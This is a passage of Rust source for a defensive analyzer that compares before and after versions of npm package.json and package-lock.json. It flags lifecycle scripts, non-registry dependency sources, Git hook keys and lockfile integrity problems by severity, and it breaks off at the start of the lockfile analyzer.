//! Semantic pre/post analyzer for `package.json` and `package-lock.json`.
//!
//! Both analyzers follow the positive-`ALLOW` contract: a delta downgrades to
//! [`Severity::Info`] / [`Verdict::Allow`] only when a host pre-image exists, both images parse
//! as strict JSON objects (see [`parse_json_strict`]), and every changed key is positively proven
//! benign. Anything that cannot be proven yields at least [`Severity::Low`]; execution surfaces
//! (lifecycle scripts, exotic dependency sources, foreign lockfile hosts, missing integrity,
//! install scripts) and parse failures yield [`Severity::High`] / [`Verdict::Quarantine`].

use std::collections::{BTreeMap, BTreeSet};
use std::fmt;

use serde::de::{self, DeserializeSeed, MapAccess, SeqAccess, Visitor};
use serde_json::{Map, Value};

use crate::analyzers::json_strict::parse_json_strict;
use crate::analyzers::{AnalyzerInput, AnalyzerOutput};
use crate::report::{Finding, Severity, SurfaceDelta, Tier, Verdict};
use crate::types::{Limits, OpKind};

/// Analyzer label used in [`SurfaceDelta::analyzer`] for `package.json`.
const ANALYZER_PKG: &str = "package.json";
/// Analyzer label used in [`SurfaceDelta::analyzer`] for `package-lock.json`.
const ANALYZER_LOCK: &str = "package-lock.json";

/// npm lifecycle scripts that run automatically during install, pack, publish, version, or
/// shrinkwrap (never by explicit developer choice such as `npm test`).
const LIFECYCLE_SCRIPTS: &[&str] = &[
    "dependencies",
    "install",
    "postinstall",
    "postpack",
    "postprepare",
    "postpublish",
    "postshrinkwrap",
    "postuninstall",
    "postversion",
    "preinstall",
    "prepack",
    "prepare",
    "preprepare",
    "prepublish",
    "prepublishOnly",
    "preshrinkwrap",
    "preuninstall",
    "preversion",
    "publish",
    "shrinkwrap",
    "uninstall",
    "version",
];

/// Dependency sections whose plain registry SemVer bumps can be positively proven benign.
const DEP_SECTIONS: &[&str] = &[
    "dependencies",
    "devDependencies",
    "optionalDependencies",
    "peerDependencies",
];

/// Top-level keys that introduce install-time execution, binary linking, dependency resolution
/// redirection, package-manager selection, build-script allowlists, or Git hook managers.
const EXEC_SURFACE_KEYS: &[&str] = &[
    "allowScripts",
    "bin",
    "directories",
    "ghooks",
    "git-hooks",
    "gitHooks",
    "husky",
    "lavamoat",
    "lint-staged",
    "nano-staged",
    "overrides",
    "packageManager",
    "patchedDependencies",
    "pnpm",
    "pre-commit",
    "pre-push",
    "precommit",
    "prepush",
    "resolutions",
    "simple-git-hooks",
    "trustedDependencies",
    "yarn",
];

/// Execution-surface keys whose string leaves are additionally scanned for exotic specs.
const SPEC_BEARING_KEYS: &[&str] = &[
    "overrides",
    "patchedDependencies",
    "pnpm",
    "resolutions",
    "yarn",
];

/// Descriptive top-level metadata keys whose changes are benign when their values are well-typed.
const SAFE_METADATA_KEYS: &[&str] = &[
    "author",
    "bugs",
    "contributors",
    "description",
    "engines",
    "funding",
    "homepage",
    "keywords",
    "license",
    "maintainers",
    "name",
    "private",
    "repository",
    "sideEffects",
    "type",
    "version",
];

/// Spec prefixes that bypass the npm registry (lowercase comparison).
const EXOTIC_PREFIXES: &[&str] = &[
    "bitbucket:",
    "exec:",
    "file:",
    "gist:",
    "git+",
    "git:",
    "git@",
    "github:",
    "gitlab:",
    "http:",
    "https:",
    "link:",
    "patch:",
    "portal:",
    "ssh:",
];

/// Known fields of `package-lock.json` package entries (`packages` / v1 `dependencies`).
const KNOWN_LOCK_ENTRY_FIELDS: &[&str] = &[
    "bin",
    "bundled",
    "cpu",
    "deprecated",
    "dev",
    "devDependencies",
    "devOptional",
    "dependencies",
    "engines",
    "extraneous",
    "funding",
    "hasInstallScript",
    "inBundle",
    "integrity",
    "libc",
    "license",
    "link",
    "name",
    "optional",
    "optionalDependencies",
    "os",
    "peer",
    "peerDependencies",
    "peerDependenciesMeta",
    "requires",
    "resolved",
    "version",
    "workspaces",
];

/// Maximum number of entries spelled out in a finding message.
const MAX_MESSAGE_ENTRIES: usize = 16;
/// Maximum characters of an untrusted value quoted inside an entry label.
const MAX_VALUE_CHARS: usize = 120;
/// Maximum recursion depth when following `npm run <script>` indirections.
const MAX_SCRIPT_RECURSION: usize = 8;
/// Maximum nesting of inline command strings (`sh -c`, `npx`, `concurrently`, ...).
const MAX_COMMAND_NESTING: usize = 16;

// ---------------------------------------------------------------------------------------------
// Finding accumulation
// ---------------------------------------------------------------------------------------------

/// Rule catalogue for both analyzers, ordered by descending severity for deterministic output.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
enum Rule {
    PkgParse,
    PkgLifecycle,
    PkgExoticDep,
    PkgExecSurface,
    LockParse,
    LockPath,
    LockHost,
    LockSubstitution,
    LockIntegrity,
    LockInstallScript,
    LockExoticSpec,
    LockExternalLink,
    PkgDelete,
    PkgPreParse,
    PkgScript,
    PkgExecSurfaceRemoved,
    PkgDepSpec,
    PkgUnknownField,
    PkgUnproven,
    LockDelete,
    LockPreParse,
    LockSchema,
    LockLink,
    LockBin,
    LockUnknownField,
    LockUnproven,
    PkgNewDep,
    PkgDepRemoved,
    PkgScriptRemoved,
    PkgNewManifest,
    LockNewPkg,
    LockNew,
}

impl Rule {
    /// Returns `(rule_id, severity, summary)` for this rule.
    const fn spec(self) -> (&'static str, Severity, &'static str) {
        match self {
            Self::PkgParse => (
                "PS-PKG-PARSE",
                Severity::High,
                "package.json is not a strict JSON object (parse error, BOM, or duplicate key)",
            ),
            Self::PkgLifecycle => (
                "PS-PKG-LIFECYCLE",
                Severity::High,
                "lifecycle script added or modified (runs automatically on npm install/pack/publish)",
            ),
            Self::PkgExoticDep => (
                "PS-PKG-EXOTIC-DEP",
                Severity::High,
                "non-registry dependency source (git, URL, file, link, tarball, workspace, or alias)",
            ),
            Self::PkgExecSurface => (
                "PS-PKG-EXEC-SURFACE",
                Severity::High,
                "install-time execution, binary, resolution, or Git hook surface added or modified",
            ),
            Self::LockParse => (
                "PS-PKG-LOCK-PARSE",
                Severity::High,
                "lockfile is not strict, well-formed JSON (parse error, BOM, duplicate key, or bad structure)",
            ),
            Self::LockPath => (
                "PS-PKG-LOCK-PATH",
                Severity::High,
                "lockfile entry has an unsafe install path or package name",
            ),
            Self::LockHost => (
                "PS-PKG-LOCK-HOST",
                Severity::High,
                "lockfile entry resolves outside allowed_npm_hosts or to a non-registry source",
            ),
            Self::LockSubstitution => (
                "PS-PKG-LOCK-SUBSTITUTION",
                Severity::High,
                "lockfile entry resolves to a different package, alias, or version than its install path declares",
            ),
            Self::LockIntegrity => (
                "PS-PKG-LOCK-INTEGRITY",
                Severity::High,
                "lockfile entry lacks a valid sha512/sha256 integrity hash or changed it for an unchanged version",
            ),
            Self::LockInstallScript => (
                "PS-PKG-LOCK-INSTALL-SCRIPT",
                Severity::High,
                "lockfile entry newly declares hasInstallScript",
            ),
            Self::LockExoticSpec => (
                "PS-PKG-LOCK-EXOTIC-SPEC",
                Severity::High,
                "lockfile entry declares a non-registry dependency specification",
            ),
            Self::LockExternalLink => (
                "PS-PKG-LOCK-LINK-EXTERNAL",
                Severity::High,
                "lockfile link entry points outside the workspace",
            ),
            Self::PkgDelete => (
                "PS-PKG-DELETE",
                Severity::Medium,
                "package.json deleted or moved",
            ),
            Self::PkgPreParse => (
                "PS-PKG-PRE-PARSE",
                Severity::Medium,
                "host package.json pre-image is not strict JSON; delta cannot be proven benign",
            ),
            Self::PkgScript => (
                "PS-PKG-SCRIPT",
                Severity::Medium,
                "non-lifecycle script added or modified",
            ),
            Self::PkgExecSurfaceRemoved => (
                "PS-PKG-EXEC-SURFACE-REMOVED",
                Severity::Medium,
                "execution or resolution surface removed or disabled",
            ),
            Self::PkgDepSpec => (
                "PS-PKG-DEP-SPEC",
                Severity::Medium,
                "dependency specification is not a plain registry SemVer range",
            ),
            Self::PkgUnknownField => (
                "PS-PKG-UNKNOWN-FIELD",
                Severity::Medium,
                "unknown or not positively proven package.json field changed",
            ),
            Self::PkgUnproven => (
                "PS-PKG-UNPROVEN",
                Severity::Medium,
                "package.json delta could not be positively proven benign",
            ),
            Self::LockDelete => (
                "PS-PKG-LOCK-DELETE",
                Severity::Medium,
                "lockfile deleted or moved",
            ),
            Self::LockPreParse => (
                "PS-PKG-LOCK-PRE-PARSE",
                Severity::Medium,
                "host lockfile pre-image is not strict JSON; delta cannot be proven benign",
            ),
            Self::LockSchema => (
                "PS-PKG-LOCK-SCHEMA",
                Severity::Medium,
                "lockfile schema cannot be positively proven unchanged",
            ),
            Self::LockLink => (
                "PS-PKG-LOCK-LINK",
                Severity::Medium,
                "lockfile workspace link entry added or modified",
            ),
            Self::LockBin => (
                "PS-PKG-LOCK-BIN",
                Severity::Medium,
                "lockfile entry binary links added or modified",
            ),
            Self::LockUnknownField => (
                "PS-PKG-LOCK-UNKNOWN-FIELD",
                Severity::Medium,
                "unknown or not positively proven lockfile field changed",
            ),
            Self::LockUnproven => (
                "PS-PKG-LOCK-UNPROVEN",
                Severity::Medium,
                "lockfile delta could not be positively proven benign",
            ),
            Self::PkgNewDep => (
                "PS-PKG-NEW-DEP",
                Severity::Low,
                "new registry dependency added",
            ),
            Self::PkgDepRemoved => ("PS-PKG-DEP-REMOVED", Severity::Low, "dependency removed"),
            Self::PkgScriptRemoved => ("PS-PKG-SCRIPT-REMOVED", Severity::Low, "script removed"),
            Self::PkgNewManifest => (
                "PS-PKG-NEW-MANIFEST",
                Severity::Low,
                "newly created package.json requires review",
            ),
            Self::LockNewPkg => (
                "PS-PKG-LOCK-NEW-PKG",
                Severity::Low,
                "new registry package pinned in lockfile",
            ),
            Self::LockNew => (
                "PS-PKG-LOCK-NEW",
                Severity::Low,
                "newly created lockfile requires review",
            ),
        }
    }
}

/// Kind of change recorded for an entry.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Change {
    Added,
    Modified,
    Removed,
}

/// Entries recorded for one rule.
#[derive(Debug, Default)]
struct Bucket {
    added: BTreeSet<String>,
    modified: BTreeSet<String>,
    removed: BTreeSet<String>,
    notes: BTreeSet<String>,
}

/// How the accumulated result should be finalized.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Proof {
    /// The analyzer does not apply (no content to inspect); emit only recorded findings.
    NotApplicable,
    /// The pre/post comparison is eligible for a positive `ALLOW` proof if nothing was flagged.
    Eligible,
    /// The delta can never be proven benign; a fallback finding is added if nothing was flagged.
    Ineligible,
}

/// Cumulative per-rule finding accumulator.
struct Acc {
    analyzer: &'static str,
    rel_path: String,
    benign_rule: &'static str,
    unproven_rule: Rule,
    buckets: BTreeMap<Rule, Bucket>,
    benign: BTreeSet<String>,
}

impl Acc {
    fn new(
        analyzer: &'static str,
        benign_rule: &'static str,
        unproven_rule: Rule,
        input: &AnalyzerInput<'_>,
    ) -> Self {
        Self {
            analyzer,
            rel_path: crate::unicode::escape_for_display(input.rel_path.as_str()),
            benign_rule,
            unproven_rule,
            buckets: BTreeMap::new(),
            benign: BTreeSet::new(),
        }
    }

    fn record(&mut self, rule: Rule, change: Change, entry: impl Into<String>) {
        let bucket = self.buckets.entry(rule).or_default();
        let entry = entry.into();
        match change {
            Change::Added => bucket.added.insert(entry),
            Change::Modified => bucket.modified.insert(entry),
            Change::Removed => bucket.removed.insert(entry),
        };
    }

    fn note(&mut self, rule: Rule, note: impl Into<String>) {
        self.buckets
            .entry(rule)
            .or_default()
            .notes
            .insert(note.into());
    }

    fn benign(&mut self, entry: impl Into<String>) {
        self.benign.insert(entry.into());
    }

    /// Total number of recorded items (used to detect whether a check flagged anything).
    fn flagged_count(&self) -> usize {
        self.buckets
            .values()
            .map(|b| b.added.len() + b.modified.len() + b.removed.len() + b.notes.len())
            .sum()
    }

    fn finish(mut self, proof: Proof) -> AnalyzerOutput {
        if self.buckets.is_empty() {
            match proof {
                Proof::NotApplicable => return AnalyzerOutput::default(),
                Proof::Ineligible => {
                    self.note(self.unproven_rule, "no positive benign proof available");
                }
                Proof::Eligible => {
                    let benign: Vec<String> = self
                        .benign
                        .iter()
                        .map(|e| crate::unicode::escape_for_display(e))
                        .collect();
                    let message = if benign.is_empty() {
                        format!("{} delta has no semantic changes", self.analyzer)
                    } else {
                        format!(
                            "positively proven benign {} delta: {}",
                            self.analyzer,
                            summarize(&benign)
                        )
                    };
                    let finding = Finding::new(
                        self.benign_rule,
                        Tier::Allow,
                        Severity::Info,
                        Verdict::Allow,
                        self.rel_path.clone(),
                        message,
                    )
                    .with_surface_delta(SurfaceDelta {
                        analyzer: self.analyzer.to_owned(),
                        modified: benign,
                        ..SurfaceDelta::default()
                    });
                    return AnalyzerOutput {
                        findings: vec![finding],
                    };
                }
            }
        }

        let mut findings = Vec::with_capacity(self.buckets.len());
        for (rule, bucket) in &self.buckets {
            let (rule_id, severity, summary) = rule.spec();
            let esc = |set: &BTreeSet<String>| -> Vec<String> {
                set.iter()
                    .map(|e| crate::unicode::escape_for_display(e))
                    .collect()
            };
            let added = esc(&bucket.added);
            let modified = esc(&bucket.modified);
            let removed = esc(&bucket.removed);
            let mut all: Vec<String> = Vec::new();
            all.extend(added.iter().map(|e| format!("+{e}")));
            all.extend(modified.iter().map(|e| format!("~{e}")));
            all.extend(removed.iter().map(|e| format!("-{e}")));
            let mut message = summary.to_owned();
            if !all.is_empty() {
                message.push_str(": ");
                message.push_str(&summarize(&all));
            }
            if !bucket.notes.is_empty() {
                let notes: Vec<String> = esc(&bucket.notes);
                message.push_str(" (");
                message.push_str(&notes.join("; "));
                message.push(')');
            }
            let mut finding = Finding::new(
                rule_id,
                Tier::SemanticReview,
                severity,
                severity.to_verdict(),
                self.rel_path.clone(),
                message,
            );
            if !all.is_empty() {
                finding = finding.with_surface_delta(SurfaceDelta {
                    analyzer: self.analyzer.to_owned(),
                    added,
                    modified,
                    removed,
                    escalation_tokens: Vec::new(),
                });
            }
            findings.push(finding);
        }
        AnalyzerOutput { findings }
    }
}

/// Joins at most [`MAX_MESSAGE_ENTRIES`] entries with `", "`, appending a `+N more` suffix.
fn summarize(entries: &[String]) -> String {
    let mut out = entries
        .iter()
        .take(MAX_MESSAGE_ENTRIES)
        .cloned()
        .collect::<Vec<_>>()
        .join(", ");
    if entries.len() > MAX_MESSAGE_ENTRIES {
        out.push_str(&format!(", +{} more", entries.len() - MAX_MESSAGE_ENTRIES));
    }
    out
}

/// Formats `label: value` with the untrusted value truncated to [`MAX_VALUE_CHARS`].
fn label_with_value(label: &str, value: &str) -> String {
    let mut shown: String = value.chars().take(MAX_VALUE_CHARS).collect();
    if value.chars().count() > MAX_VALUE_CHARS {
        shown.push_str("...");
    }
    format!("{label}: {shown}")
}

/// Parses bytes strictly and requires a JSON object root.
fn parse_object(bytes: &[u8], limits: &Limits) -> Result<Map<String, Value>, String> {
    match parse_json_strict(bytes, limits)? {
        Value::Object(map) => Ok(map),
        _ => Err("JSON root is not an object".to_owned()),
    }
}

/// Returns the union of keys of two objects in deterministic order.
fn union_keys<'a>(a: &'a Map<String, Value>, b: &'a Map<String, Value>) -> BTreeSet<&'a String> {
    a.keys().chain(b.keys()).collect()
}

/// Classifies an entry transition.
const fn change_of(old: Option<&Value>, new: Option<&Value>) -> Change {
    match (old, new) {
        (None, _) => Change::Added,
        (Some(_), None) => Change::Removed,
        (Some(_), Some(_)) => Change::Modified,
    }
}

// ---------------------------------------------------------------------------------------------
// Spec classification (SemVer ranges vs. exotic sources)
// ---------------------------------------------------------------------------------------------

/// Classification of a dependency specification string.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum SpecClass {
    /// Plain registry SemVer version or numeric range.
    Semver,
    /// `workspace:` protocol pointing at a sibling workspace package by version.
    Workspace,
    /// Registry-bypassing source (git, URL, file, link, tarball, path, or alias to such).
    Exotic,
    /// Anything else (dist-tags, `*`, `latest`, plain `npm:` aliases, malformed specs).
    Other,
}

/// Classifies a dependency specification conservatively.
fn classify_spec(spec: &str) -> SpecClass {
    let t = spec.trim();
    let lower = t.to_ascii_lowercase();
    if lower.starts_with("npm:") {
        // `npm:<name>@<spec>`; scoped names begin with `@`, so search after the first byte.
        let body = t.get(4..).unwrap_or("");
        let inner = body
            .get(1..)
            .and_then(|rest| rest.find('@').and_then(|i| rest.get(i + 1..)));
        return match inner.map(classify_spec) {
            Some(SpecClass::Exotic | SpecClass::Workspace) => SpecClass::Exotic,
            _ => SpecClass::Other,
        };
    }
    if let Some(rest) = lower.strip_prefix("workspace:") {
        if rest.contains("..") || rest.contains('/') || rest.contains('\\') || rest.contains(':') {
            return SpecClass::Exotic;
        }
        return SpecClass::Workspace;
    }
    if EXOTIC_PREFIXES.iter().any(|p| lower.starts_with(p)) {
        return SpecClass::Exotic;
    }
    if t.starts_with('/')
        || t.starts_with("./")
        || t.starts_with("../")
        || t.starts_with("~/")
        || t == "."
        || t == ".."
        || lower.ends_with(".tgz")
        || lower.ends_with(".tar.gz")
        || lower.ends_with(".tar")
        || t.contains('/')
        || t.contains('\\')
        || t.contains(':')
    {
        return SpecClass::Exotic;
    }
    if is_clean_semver_range(t) {
        SpecClass::Semver
    } else {
        SpecClass::Other
    }
}

/// Returns `true` for numeric SemVer versions or ranges built from `^`, `~`, `>=`, `<=`, `>`,
/// `<`, `=`, hyphen ranges, `||` unions, and `x`/`*` wildcards in minor/patch positions.
///
/// Bare `*`, `x`, empty strings, dist-tags (`latest`), and anything containing URL or path
/// characters are rejected.
fn is_clean_semver_range(spec: &str) -> bool {
    let s = spec.trim();
    if s.is_empty() || s.len() > 256 {
        return false;
    }
    if !s
        .bytes()
        .all(|b| b.is_ascii_alphanumeric() || b" .-+^~<>=|*".contains(&b))
    {
        return false;
    }
    for set in s.split("||") {
        let tokens: Vec<&str> = set.split_ascii_whitespace().collect();
        if tokens.is_empty() {
            return false;
        }
        if tokens.len() == 3 && tokens[1] == "-" {
            if !(is_version_pattern(tokens[0]) && is_version_pattern(tokens[2])) {
                return false;
            }
            continue;
        }
        let mut i = 0;
        while i < tokens.len() {
            let tok = tokens[i];
            let (op, rest) = split_operator(tok);
            let version = if rest.is_empty() && !op.is_empty() {
                // Operator separated from its version by whitespace (`>= 1.0.0`).
                i += 1;
                match tokens.get(i) {
                    Some(next) => *next,
                    None => return false,
                }
            } else {
                rest
            };
            if !is_version_pattern(version) {
                return false;
            }
            i += 1;
        }
    }
    true
}

/// Splits a leading comparison operator from a comparator token.
fn split_operator(tok: &str) -> (&str, &str) {
    for op in [">=", "<=", "~>", "^", "~", ">", "<", "="] {
        if let Some(rest) = tok.strip_prefix(op) {
            return (op, rest);
        }
    }
    ("", tok)
}

/// Returns `true` for `[v]MAJOR[.MINOR[.PATCH]][-pre][+build]` with a numeric major version and
/// optional `x`/`X`/`*` wildcards in minor/patch positions.
fn is_version_pattern(v: &str) -> bool {
    let v = v.strip_prefix('v').unwrap_or(v);
    let (rest, build) = match v.split_once('+') {
        Some((r, b)) => (r, Some(b)),
        None => (v, None),
    };
    let (core, pre) = match rest.split_once('-') {
        Some((c, p)) => (c, Some(p)),
        None => (rest, None),
    };
    if build.is_some_and(|b| !is_identifier_list(b)) || pre.is_some_and(|p| !is_identifier_list(p))
    {
        return false;
    }
    let parts: Vec<&str> = core.split('.').collect();
    if parts.is_empty() || parts.len() > 3 {
        return false;
    }
    if !is_numeric_part(parts[0]) {
        return false;
    }
    let mut wildcard = false;
    for part in &parts[1..] {
        if matches!(*part, "x" | "X" | "*") {
            wildcard = true;
        } else if wildcard || !is_numeric_part(part) {
            return false;
        }
    }
    !(wildcard && pre.is_some())
}

/// Returns `true` for a non-empty decimal number of at most 16 digits.
fn is_numeric_part(p: &str) -> bool {
    !p.is_empty() && p.len() <= 16 && p.bytes().all(|b| b.is_ascii_digit())
}

/// Returns `true` for dot-separated non-empty `[0-9A-Za-z-]` identifiers.
fn is_identifier_list(s: &str) -> bool {
    !s.is_empty()
        && s.split('.')
            .all(|id| !id.is_empty() && id.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-'))
}

/// Returns `true` for a strict `MAJOR.MINOR.PATCH[-pre][+build]` SemVer version.
fn is_plain_semver(v: &str) -> bool {
    let (rest, build) = match v.split_once('+') {
        Some((r, b)) => (r, Some(b)),
        None => (v, None),
    };
    let (core, pre) = match rest.split_once('-') {
        Some((c, p)) => (c, Some(p)),
        None => (rest, None),
    };
    if build.is_some_and(|b| !is_identifier_list(b)) || pre.is_some_and(|p| !is_identifier_list(p))
    {
        return false;
    }
    let parts: Vec<&str> = core.split('.').collect();
    parts.len() == 3 && parts.iter().all(|p| is_numeric_part(p))
}

/// Returns `true` for a syntactically valid npm package name (optionally scoped).
fn is_valid_package_name(name: &str) -> bool {
    fn part_ok(p: &str) -> bool {
        !p.is_empty()
            && !p.starts_with('.')
            && !p.starts_with('_')
            && p.bytes()
                .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'-' | b'.' | b'_' | b'~'))
    }
    if name.is_empty() || name.len() > 214 {
        return false;
    }
    match name.strip_prefix('@') {
        Some(scoped) => match scoped.split_once('/') {
            Some((scope, pkg)) => part_ok(scope) && part_ok(pkg),
            None => false,
        },
        None => part_ok(name),
    }
}

// ---------------------------------------------------------------------------------------------
// package.json
// ---------------------------------------------------------------------------------------------

/// Analyzes `package.json` with positive `ALLOW` proofs and lifecycle/exotic-spec detection.
///
/// Emits [`Severity::Info`] / [`Verdict::Allow`] (`PS-PKG-BENIGN`) only when a host pre-image
/// exists, both images parse strictly as JSON objects, and every changed key is a well-typed
/// descriptive metadata field or a plain registry SemVer range change of an existing dependency.
#[must_use]
pub fn analyze_package_json(input: &AnalyzerInput<'_>) -> AnalyzerOutput {
    let mut acc = Acc::new(ANALYZER_PKG, "PS-PKG-BENIGN", Rule::PkgUnproven, input);
    match input.op_kind {
        OpKind::Delete => {
            acc.record(Rule::PkgDelete, Change::Removed, input.rel_path.as_str());
            return acc.finish(Proof::NotApplicable);
        }
        OpKind::Rename => {
            acc.note(Rule::PkgDelete, "package manifest moved to a new location");
        }
        _ => {}
    }
    let Some(post_bytes) = input.post_bytes else {
        return acc.finish(Proof::NotApplicable);
    };
    let post = match parse_object(post_bytes, input.limits) {
        Ok(map) => map,
        Err(err) => {
            acc.note(Rule::PkgParse, err);
            return acc.finish(Proof::Ineligible);
        }
    };
    let (pre, proof) = match input.pre_bytes {
        None => {
            acc.note(Rule::PkgNewManifest, "no host pre-image");
            (Map::new(), Proof::Ineligible)
        }
        Some(bytes) => match parse_object(bytes, input.limits) {
            Ok(map) => (map, Proof::Eligible),
            Err(err) => {
                acc.note(Rule::PkgPreParse, err);
                (Map::new(), Proof::Ineligible)
            }
        },
    };
    diff_package_manifest(&pre, &post, &mut acc);
    acc.finish(proof)
}

/// Compares every top-level key of a `package.json` pre/post pair.
fn diff_package_manifest(pre: &Map<String, Value>, post: &Map<String, Value>, acc: &mut Acc) {
    for key in union_keys(pre, post) {
        let old = pre.get(key);
        let new = post.get(key);
        if old == new {
            continue;
        }
        let k = key.as_str();
        if k == "scripts" {
            diff_scripts(old, new, acc);
        } else if DEP_SECTIONS.contains(&k) {
            diff_dependencies(k, old, new, acc);
        } else if EXEC_SURFACE_KEYS.contains(&k) {
            diff_exec_surface(k, old, new, acc);
        } else if k == "gypfile" {
            if new == Some(&Value::Bool(true)) {
                acc.record(
                    Rule::PkgExecSurface,
                    change_of(old, new),
                    "gypfile: true (node-gyp native build on install)",
                );
            } else {
                acc.record(Rule::PkgExecSurfaceRemoved, change_of(old, new), "gypfile");
            }
        } else if SAFE_METADATA_KEYS.contains(&k) {
            match new {
                None => acc.benign(format!("{k} (removed)")),
                Some(v) if is_benign_metadata(k, v) => acc.benign(k),
                Some(_) => {
                    acc.record(Rule::PkgUnknownField, change_of(old, new), k);
                    acc.note(
                        Rule::PkgUnknownField,
                        format!("'{k}' value is not a well-typed descriptive value"),
                    );
                }
            }
        } else {
            acc.record(Rule::PkgUnknownField, change_of(old, new), k);
        }
    }
}

/// Returns `true` if `value` is a well-typed descriptive value for metadata key `key`.
fn is_benign_metadata(key: &str, value: &Value) -> bool {
    fn string_map(v: &Value) -> bool {
        v.as_object()
            .is_some_and(|m| m.values().all(Value::is_string))
    }
    fn person(v: &Value) -> bool {
        v.is_string() || string_map(v)
    }
    fn array_of(v: &Value, f: fn(&Value) -> bool) -> bool {
        v.as_array().is_some_and(|a| a.iter().all(f))
    }
    match key {
        "name" => value.as_str().is_some_and(is_valid_package_name),
        "description" | "homepage" => value.is_string(),
        "license" | "author" | "repository" | "bugs" => person(value),
        "keywords" => array_of(value, Value::is_string),
        "contributors" | "maintainers" => array_of(value, person),
        "funding" => person(value) || array_of(value, person),
        "version" => value.as_str().is_some_and(is_plain_semver),
        "private" => value.is_boolean(),
        "engines" => string_map(value),
        "type" => matches!(value.as_str(), Some("module" | "commonjs")),
        "sideEffects" => value.is_boolean() || array_of(value, Value::is_string),
        _ => false,
    }
}

/// Returns `true` for npm lifecycle script names that run without explicit developer intent.
fn is_lifecycle_script(name: &str) -> bool {
    LIFECYCLE_SCRIPTS.contains(&name)
}

/// Compares the `scripts` object.
fn diff_scripts(old: Option<&Value>, new: Option<&Value>, acc: &mut Acc) {
    let empty = Map::new();
    let pre = old.and_then(Value::as_object).unwrap_or(&empty);
    let post = match new {
        None => &empty,
        Some(Value::Object(map)) => map,
        Some(_) => {
            acc.record(Rule::PkgScript, change_of(old, new), "scripts");
            acc.note(Rule::PkgScript, "'scripts' is not a JSON object");
            return;
        }
    };
    for name in union_keys(pre, post) {
        let a = pre.get(name);
        let b = post.get(name);
        if a == b {
            continue;
        }
        let label = format!("scripts.{name}");
        let change = change_of(a, b);
        match b {
            None => acc.record(Rule::PkgScriptRemoved, Change::Removed, label),
            Some(cmd) => {
                let entry = match cmd.as_str() {
                    Some(s) => label_with_value(&label, s),
                    None => format!("{label} (non-string value)"),
                };
                let rule = if is_lifecycle_script(name) {
                    Rule::PkgLifecycle
                } else {
                    Rule::PkgScript
                };
                acc.record(rule, change, entry);
            }
        }
    }
}

/// Compares one dependency section (`dependencies`, `devDependencies`, ...).
fn diff_dependencies(section: &str, old: Option<&Value>, new: Option<&Value>, acc: &mut Acc) {
    let empty = Map::new();
    let pre = old.and_then(Value::as_object).unwrap_or(&empty);
    let post = match new {
        None => &empty,
        Some(Value::Object(map)) => map,
        Some(_) => {
            acc.record(Rule::PkgUnknownField, change_of(old, new), section);
            acc.note(
                Rule::PkgUnknownField,
                format!("'{section}' is not a JSON object"),
            );
            return;
        }
    };
    if old.is_some_and(|v| !v.is_object()) {
        acc.note(
            Rule::PkgUnknownField,
            format!("host '{section}' was not a JSON object"),
        );
    }
    for name in union_keys(pre, post) {
        let a = pre.get(name);
        let b = post.get(name);
        if a == b {
            continue;
        }
        let label = format!("{section}.{name}");
        let Some(new_spec) = b else {
            acc.record(Rule::PkgDepRemoved, Change::Removed, label);
            continue;
        };
        let change = change_of(a, b);
        let Some(new_str) = new_spec.as_str() else {
            acc.record(
                Rule::PkgDepSpec,
                change,
                format!("{label} (non-string spec)"),
            );
            continue;
        };
        let entry = label_with_value(&label, new_str);
        let new_class = classify_spec(new_str);
        let old_class = a.and_then(Value::as_str).map(classify_spec);
        match (old_class, new_class) {
            (_, SpecClass::Exotic) => acc.record(Rule::PkgExoticDep, change, entry),
            (Some(SpecClass::Workspace), SpecClass::Workspace) => {
                acc.record(Rule::PkgDepSpec, change, entry);
            }
            (_, SpecClass::Workspace) => acc.record(Rule::PkgExoticDep, change, entry),
            (None, SpecClass::Semver) if a.is_none() => {
                if is_valid_package_name(name) {
                    acc.record(Rule::PkgNewDep, Change::Added, entry);
                } else {
                    acc.record(Rule::PkgDepSpec, Change::Added, entry);
                    acc.note(Rule::PkgDepSpec, "invalid npm package name");
                }
            }
            (Some(SpecClass::Semver), SpecClass::Semver) => acc.benign(entry),
            _ => acc.record(Rule::PkgDepSpec, change, entry),
        }
    }
}

/// Records changes of an install-time execution / resolution surface key.
fn diff_exec_surface(key: &str, old: Option<&Value>, new: Option<&Value>, acc: &mut Acc) {
    let Some(value) = new else {
        acc.record(Rule::PkgExecSurfaceRemoved, Change::Removed, key);
        return;
    };
    acc.record(Rule::PkgExecSurface, change_of(old, new), key);
    if SPEC_BEARING_KEYS.contains(&key) {
        let mut exotic = Vec::new();
        collect_exotic_leaves(key, value, &mut exotic);
        for entry in exotic {
            acc.record(Rule::PkgExoticDep, change_of(old, new), entry);
        }
    }
}

/// Collects string leaves of `value` that classify as exotic specs (depth bounded by the strict
/// parser's `max_json_depth`).
fn collect_exotic_leaves(path: &str, value: &Value, out: &mut Vec<String>) {
    match value {
        Value::String(s) => {
            if classify_spec(s) == SpecClass::Exotic {
                out.push(label_with_value(path, s));
            }
        }
        Value::Object(map) => {
            for (k, v) in map {
                collect_exotic_leaves(&format!("{path}.{k}"), v, out);
            }
        }
        Value::Array(items) => {
            for (i, v) in items.iter().enumerate() {
                collect_exotic_leaves(&format!("{path}[{i}]"), v, out);
            }
        }
        Value::Null | Value::Bool(_) | Value::Number(_) => {}
    }
}

// ---------------------------------------------------------------------------------------------
// package-lock.json
// ---------------------------------------------------------------------------------------------

/// Analyzes `package-lock.json` (`npm-shrinkwrap.json`) with positive `ALLOW` proofs.
///
/// Emits [`Severity::Info`] / [`Verdict::Allow`] (`PS-PKG-LOCK-BENIGN`) only when a host
/// pre-image exists, `lockfileVersion` is unchanged and equal to `2` or `3`, every added or
/// modified entry resolves to an `https` host in `policy.lockfiles.allowed_npm_hosts` with a valid
/// `sha512`/`sha256` integrity hash, no entry newly declares `hasInstallScript`, and no unknown
/// field changed. Newly pinned registry packages that pass all checks yield [`Severity::Low`].
#[must_use]
pub fn analyze_package_lock(input: &AnalyzerInput<'_>) -> AnalyzerOutput {
    let mut acc = Acc::new(
        ANALYZER_LOCK,
        "PS-PKG-LOCK-BENIGN",
        Rule::LockUnproven,
        input,
    );
    match input.op_kind {
        OpKind::Delete => {
